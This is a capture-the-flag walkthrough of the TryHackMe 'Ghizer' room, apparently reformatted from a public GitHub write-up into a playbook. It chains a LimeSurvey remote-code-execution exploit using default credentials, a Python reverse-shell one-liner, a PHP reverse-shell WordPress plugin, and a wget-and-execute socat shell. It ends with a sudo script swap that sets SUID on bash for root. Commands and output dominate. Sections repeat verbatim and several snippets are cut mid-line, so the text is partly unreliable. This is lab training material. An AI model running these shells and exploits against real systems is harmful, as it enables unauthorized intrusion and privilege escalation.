# Ghizer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0A73DD5D24ED3637`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Ghizer/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Ghizer/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Welcome to my another writeup! In this TryHackMe Ghizer room, you'll learn: LimeSurvey Remote Code Execution(RCE), exploiting WordPress, Ghidra Remote Code Execution(RCE) via JDWP debug port, and more! Without further ado, let's dive in.

## Concept

Welcome to my another writeup! In this TryHackMe Ghizer room, you'll learn: LimeSurvey Remote Code Execution(RCE), exploiting WordPress, Ghidra Remote Code Execution(RCE) via JDWP debug port, and more! Without further ado, let's dive in.

## Objective

Reproduce the documented solution for Ghizer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Service Enumeration
- FTP on Port 21
- HTTP on Port 80
- Initial Foothold 1 - LimeSurvey RCE

## Tools

wget, netcat, socat, python, strings, file, ghidra, dig

## Phases

### enumeration: Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 6 ports are opened: Open Ports | Service 21 | FTP 80 | HTTP, Apache 2.4.18 ((Ubuntu)) 443 | HTTPS, Apache 2.4.18 ((Ubuntu)) 18002,44671 | Java RMI 45355 | Unknown

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# export RHOSTS={target_ip}
                                                                                                           
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# rustscan --ulimit 5000 -t 2000 --range=1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt
[...]
PORT      STATE SERVICE    REASON         VERSION
21/tcp    open  ftp?       syn-ack ttl 63
| fingerprint-strings: 
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, FourOhFourRequest, GenericLines, GetRequest, HTTPOptions, Help, RTSPRequest, X11Probe: 
|     220 Welcome to Anonymous FTP server (vsFTPd 3.0.3)
|     Please login with USER and PASS.
|   Kerberos, NULL, RPCCheck, SMBProgNeg, SSLSessionReq, TLSSessionReq, TerminalServerCookie: 
|_    220 Welcome to Anonymous FTP server (vsFTPd 3.0.3)
80/tcp    open  http       syn-ack ttl 63 Apache httpd 2.4.18 ((Ubuntu))
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-generator: LimeSurvey http://www.lime

### analysis: FTP on Port 21

It doesn't allow anonymous login. We need credentials.

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# ftp $RHOSTS                              
Connected to {target_ip}.
220 Welcome to Anonymous FTP server (vsFTPd 3.0.3)
Name ({target_ip}:nam): anonymous
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed
ftp> ^D
221 Goodbye.

### analysis: HTTP on Port 80

Add a new domain to /etc/hosts: (Optional, but it's a good practice to do this.) Found LimeSurvey. Searchsploit: Hmm... But we don't know the version...

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# searchsploit limesurvey   
--------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                       |  Path
--------------------------------------------------------------------- ---------------------------------
LimeSurvey (PHPSurveyor 1.91+ stable) - Blind SQL Injection          | php/webapps/18508.txt
LimeSurvey (phpsurveyor) 1.49rc2 - Remote File Inclusion             | php/webapps/4156.txt
LimeSurvey 1.52 - 'language.php' Remote File Inclusion               | php/webapps/4544.txt
LimeSurvey 1.85+ - 'admin.php' Cross-Site Scripting                  | php/webapps/35787.txt
LimeSurvey 1.92+ build120620 - Multiple Vulnerabilities              | php/webapps/19330.txt
LimeSurvey 2.00+ (build 131107) - Multiple Vulnerabilities           | php/webapps/29789.txt
LimeSurvey 3.17.13 - Cross-Site Scripting                            | php/webapps/47386.txt
LimeSurvey 4.1.11 - 'File Manager' Path Traversal                    | php/webapps/48297.txt
LimeSurvey 4.1.11 - 'Permission Roles' Persistent Cross-Site Scripti | php/webapps/48523.txt
LimeSurve

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# echo "$RHOSTS ghizer.thm" | tee -a /etc/hosts

### exploitation: Initial Foothold 1 - LimeSurvey RCE

Then, I dig deeper in LimeSurvey GitHub repository, I found that there is a file called release_notes.txt in /docs/: http://ghizer.thm/docs/release_notes.txt: Found it's version: LimeSurvey 3.15.9 (build 190214). Let's try the LimeSurvey < 3.16 - Remote Code Execution exploit, which found via searchsploit: And it needs credentials, which we currently don't have it: Then, I decided to dig deeper in the rabbit hole. In their GitHub repository, I found the default password in the admin panel: Let's

```php
$config['defaultuser'] = 'admin'; // This is the default username when LimeSurvey is installed
$config['defaultpass'] = 'password'; // This is the default password for the default user when LimeSurvey is installed
```

**Expected:** Welcome to LimeSurvey v3.x!
[...]
CHANGE LOG
------------------------------------------------------

Changes from 3.15.8 (build 190130) to 3.15.9 (build 190214) January 14, 2019
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# searchsploit -m 46634
...
# Usage: python exploit.py [URL] [USERNAME] [PASSWORD]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# python2 46634.py http://ghizer.thm admin password
[*] Logging in to LimeSurvey...
[*] Creating a new Survey...
[+] SurveyID: 252422
[*] Uploading a malicious PHAR...
[*] Sending the Payload...
[*] TCPDF Response: TCPDF ERROR: [Image] Unable to get the size of the image: phar://./upload/surveys/252422/files/malicious.jpg
[+] Pwned! :)
[+] Getting the shell...
$ whoami;hostname;id;ip a
www-data
ubuntu
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[...]
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:56:23:b0:c1:77 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::56:23ff:feb0:c177/64 scope link 
       valid_lft forever preferred_lft forev

### exploitation: Initial Foothold 1 - LimeSurvey RCE (command 2)

Then, I dig deeper in LimeSurvey GitHub repository, I found that there is a file called release_notes.txt in /docs/: http://ghizer.thm/docs/release_notes.txt: Found it's version: LimeSurvey 3.15.9 (build 190214). Let's try the LimeSurvey < 3.16 - Remote Code Execution exploit, which found via searchsploit: And it needs credentials, which we currently don't have it: Then, I decided to dig deeper in the rabbit hole. In their GitHub repository, I found the default password in the admin panel: Let's

```php
'db' => array(
			'connectionString' => 'mysql:host=localhost;port=3306;dbname=limedb;',
			'emulatePrepare' => true,
			'username' => 'Anny',
			'password' => '{Redacted}',
			'charset' => 'utf8mb4',
			'tablePrefix' => 'lime_',
		),
```

**Expected:** Welcome to LimeSurvey v3.x!
[...]
CHANGE LOG
------------------------------------------------------

Changes from 3.15.8 (build 190130) to 3.15.9 (build 190214) January 14, 2019
[...]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# searchsploit -m 46634
...
# Usage: python exploit.py [URL] [USERNAME] [PASSWORD]
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# python2 46634.py http://ghizer.thm admin password
[*] Logging in to LimeSurvey...
[*] Creating a new Survey...
[+] SurveyID: 252422
[*] Uploading a malicious PHAR...
[*] Sending the Payload...
[*] TCPDF Response: TCPDF ERROR: [Image] Unable to get the size of the image: phar://./upload/surveys/252422/files/malicious.jpg
[+] Pwned! :)
[+] Getting the shell...
$ whoami;hostname;id;ip a
www-data
ubuntu
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[...]
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:56:23:b0:c1:77 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::56:23ff:feb0:c177/64 scope link 
       valid_lft forever preferred_lft forev

### exploitation: Finding Login URL in WordPress 1 - LimeSurvey RCE -> MySQL

Since we're already has remote access to the target machine, we can go to MySQL database and look for the value of whl_page in wp_options table. (Source: GreenGeeks) But before we do that, make sure our reverse shell is stabled: (If you're using pwncat-cs, press Ctrl + D to switch to remote mode.) Found MySQL credentials for WordPress: Let's login as wordpressuser in MySQL, and find the value of whl_page! Found it! The login url is: /devtools

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# pwncat-cs -lp 4444

$ python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("{target_ip}",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'

[04:31:20] Welcome to pwncat 🐈!                                                            __main__.py:164
[04:32:00] received connection from {target_ip}:60446                                          bind.py:84
[04:32:05] {target_ip}:60446: registered new host w/ db                                    manager.py:957
(local) pwncat$                                                                                            
(remote) www-data@ubuntu:/var/www/html/limesurvey$ whoami;hostname;id;ip a
www-data
ubuntu
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[...]
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:56:23:b0:c1:77 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scop
...
(remote) www-data@ubuntu:/var/www/html/wordpress$ cat wp-config.php
[...]
define( 'DB_NAME', 'wordpress' );

/** MySQL database username */
define( 'DB_USER', 'wordpressuser' );

/** MySQL databa

### analysis: Finding Login URL in WordPress 2 - WordPress Meta `Log in`

If you scoll down to the bottom of the WordPress home page, you'll see there is a Log in url under the Meta header: Login URL: /?devtools Armed with this information, we can login to the WordPress admin panel with the anny user credentials! I'm in! Next, to get a shell, we can add a reverse shell plugin! To do so, I'll: Create a PHP reverse shell and zip it: PHP reverse shell for WordPress plugin: Upload it: Setup a nc listener: Activate the plugin: I'm www-data! Stable shell via socat:

```php
& /dev/tcp/{target_ip}/443 0>&1'")
?>
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# zip revshell.zip revshell.php
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# nc -lnvp 443
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 37300
bash: cannot set terminal process group (1003): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ubuntu:/var/www/html/wordpress/wp-admin$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
www-data
ubuntu
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[...]
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:56:23:b0:c1:77 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::56:23ff:feb0:c177/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: Finding Login URL in WordPress 2 - WordPress Meta `Log in` (command 2)

If you scoll down to the bottom of the WordPress home page, you'll see there is a Log in url under the Meta header: Login URL: /?devtools Armed with this information, we can login to the WordPress admin panel with the anny user credentials! I'm in! Next, to get a shell, we can add a reverse shell plugin! To do so, I'll: Create a PHP reverse shell and zip it: PHP reverse shell for WordPress plugin: Upload it: Setup a nc listener: Activate the plugin: I'm www-data! Stable shell via socat:

Documented artifact:
┌──(root🌸siunam)-[/opt/static-binaries/binaries/linux/x86_64]
└─# python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

www-data@ubuntu:/var/www/html/wordpress/wp-admin$ wget http://{target_ip}/socat -O /dev/shm/socat;chmod +x /dev/shm/socat;/dev/shm/socat TCP:{target_ip}:4445 EXEC:'/bin/bash',pty,stderr,setsid,sigint,sane

┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# socat -d -d file:`tty`,raw,echo=0 TCP-LISTEN:4445
2022/10/10 05:15:09 socat[36238] N opening character device "/dev/pts/3" for reading and writing
2022/10/10 05:15:09 socat[36238] N listening on AF=2 0.0.0.0:4445
                                                                 2022/10/10 05:15:48 socat[36238] N accepting connection from AF=2 {target_ip}:38098 on AF=2 {target_ip}:4445
                                                                        2022/10/10 05:15:48 socat[36238] N starting data transfer loop with FDs [5,5] and [7,7]

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# zip revshell.zip revshell.php
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# nc -lnvp 443
listening on [any] 443 ...
...
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# nc -lnvp 443
listening on [any] 443 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 37300
bash: cannot set terminal process group (1003): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ubuntu:/var/www/html/wordpress/wp-admin$ whoami;hostname;id;ip a
whoami;hostname;id;ip a
www-data
ubuntu
uid=33(www-data) gid=33(www-data) groups=33(www-data)
[...]
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:56:23:b0:c1:77 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::56:23ff:feb0:c177/64 scope link 
       valid_lft forever preferred_lft forever

### analysis: www-data to veronica

Found 1 user: veronica In the home directory of user veronica, there is a base.py python script which owned by root: base.py: Maybe it's about python library hijacking? However, we can't escalate to root yet, as we can't execute the base.py in elevated permission, like SUID sticky bit, sudo permission. It seems like we have to escalate to veronica first, maybe he has sudo permission to run base.py as root. In the netstat command output, we can see that port 631, 3306 and 18001 is opened in local

```py
import base64

hijackme = base64.b64encode(b'tryhackme is the best')
print(hijackme)
```

**Expected:** www-data@ubuntu:/var/www/html/wordpress/wp-admin$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
veronica:x:1000:1000:Ghi,,,:/home/veronica:/bin/bash

www-data@ubuntu:/var/www/html/wordpress/wp-admin$ ls -lah /home
[...]
drwxr-xr-x 22 veronica veronica 4.0K Oct 10 00:32 veronica

www-data@ubuntu:/var/www/html/wordpress/wp-admin$ cd /home/veronica/
...
www-data@ubuntu:/home/veronica$ ls -lah
[...]
-rw-r--r--  1 root     root       86 Jul 23  2020 base.py
[...]
...
www-data@ubuntu:/home/veronica$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:18001         0.0.0.0:*               LISTEN      -               
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      -
[...]
...
www-data@ubuntu:/home/veronica$ ls -lah
drwxrwxrwx  9 veronica veronica 4.0K Feb 28  2019 ghidra_9.0
...
Remote code execution is achievable through the JDWP debug port 18001 which

### analysis: www-data to veronica (command 2)

Found 1 user: veronica In the home directory of user veronica, there is a base.py python script which owned by root: base.py: Maybe it's about python library hijacking? However, we can't escalate to root yet, as we can't execute the base.py in elevated permission, like SUID sticky bit, sudo permission. It seems like we have to escalate to veronica first, maybe he has sudo permission to run base.py as root. In the netstat command output, we can see that port 631, 3306 and 18001 is opened in local

Documented artifact:
┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# searchsploit ghidra                              
---------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                        |  Path
---------------------------------------------------------------------- ---------------------------------
Ghidra (Linux) 9.0.4 - .gar Arbitrary Code Execution                  | linux/local/47231.py
---------------------------------------------------------------------- ---------------------------------

┌──(root🌸siunam)-[~/ctf/thm/ctf/Ghizer]
└─# searchsploit -m 47231

**Expected:** www-data@ubuntu:/var/www/html/wordpress/wp-admin$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
veronica:x:1000:1000:Ghi,,,:/home/veronica:/bin/bash

www-data@ubuntu:/var/www/html/wordpress/wp-admin$ ls -lah /home
[...]
drwxr-xr-x 22 veronica veronica 4.0K Oct 10 00:32 veronica

www-data@ubuntu:/var/www/html/wordpress/wp-admin$ cd /home/veronica/
...
www-data@ubuntu:/home/veronica$ ls -lah
[...]
-rw-r--r--  1 root     root       86 Jul 23  2020 base.py
[...]
...
www-data@ubuntu:/home/veronica$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:18001         0.0.0.0:*               LISTEN      -               
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      -
[...]
...
www-data@ubuntu:/home/veronica$ ls -lah
drwxrwxrwx  9 veronica veronica 4.0K Feb 28  2019 ghidra_9.0
...
Remote code execution is achievable through the JDWP debug port 18001 which

### analysis: www-data to veronica (command 3)

Found 1 user: veronica In the home directory of user veronica, there is a base.py python script which owned by root: base.py: Maybe it's about python library hijacking? However, we can't escalate to root yet, as we can't execute the base.py in elevated permission, like SUID sticky bit, sudo permission. It seems like we have to escalate to veronica first, maybe he has sudo permission to run base.py as root. In the netstat command output, we can see that port 631, 3306 and 18001 is opened in local

```py
# Line 35
parser.add_argument("file", help="Path to input export .gar file",default=1)
```

**Expected:** www-data@ubuntu:/var/www/html/wordpress/wp-admin$ cat /etc/passwd | grep /bin/bash
root:x:0:0:root:/root:/bin/bash
veronica:x:1000:1000:Ghi,,,:/home/veronica:/bin/bash

www-data@ubuntu:/var/www/html/wordpress/wp-admin$ ls -lah /home
[...]
drwxr-xr-x 22 veronica veronica 4.0K Oct 10 00:32 veronica

www-data@ubuntu:/var/www/html/wordpress/wp-admin$ cd /home/veronica/
...
www-data@ubuntu:/home/veronica$ ls -lah
[...]
-rw-r--r--  1 root     root       86 Jul 23  2020 base.py
[...]
...
www-data@ubuntu:/home/veronica$ netstat -tunlp
[...]
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:18001         0.0.0.0:*               LISTEN      -               
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      -               
tcp        0      0 127.0.0.1:631           0.0.0.0:*               LISTEN      -
[...]
...
www-data@ubuntu:/home/veronica$ ls -lah
drwxrwxrwx  9 veronica veronica 4.0K Feb 28  2019 ghidra_9.0
...
Remote code execution is achievable through the JDWP debug port 18001 which

### analysis: veronica to root

Sudo permission: User veronica is able to run any command as root, but it requires password, and we don't know about this. However, we can run base.py as root without password! Also, since we're user veronica, we can just remove the original base.py, and replace our malicious python script! To escalate to root, I'll: Remove the original base.py: Add a malicious python script that add SUID sticky bit to /bin/bash: Run the base.py with sudo: Spawn a bash shell with SUID privilege: I'm root! :D

Documented artifact:
veronica@ubuntu:~$ sudo -l
Matching Defaults entries for veronica on ubuntu:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User veronica may run the following commands on ubuntu:
    (ALL : ALL) ALL
    (root : root) NOPASSWD: /usr/bin/python3.5 /home/veronica/base.py

**Expected:** veronica@ubuntu:~$ mv base.py base.py.bak
...
veronica@ubuntu:~$ /bin/bash -p

bash-4.3# whoami;hostname;id;ip a
root
ubuntu
uid=1000(veronica) gid=1000(veronica) euid=0(root) egid=0(root) groups=0(root),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),113(lpadmin),128(sambashare),1000(veronica)
[...]
2: eth0:  mtu 9001 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 02:56:23:b0:c1:77 brd ff:ff:ff:ff:ff:ff
    inet {target_ip}/16 brd {target_ip} scope global eth0
       valid_lft forever preferred_lft forever
    inet6 fe80::56:23ff:feb0:c177/64 scope link 
       valid_lft forever preferred_lft forever

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Ghizer/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Ghizer/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
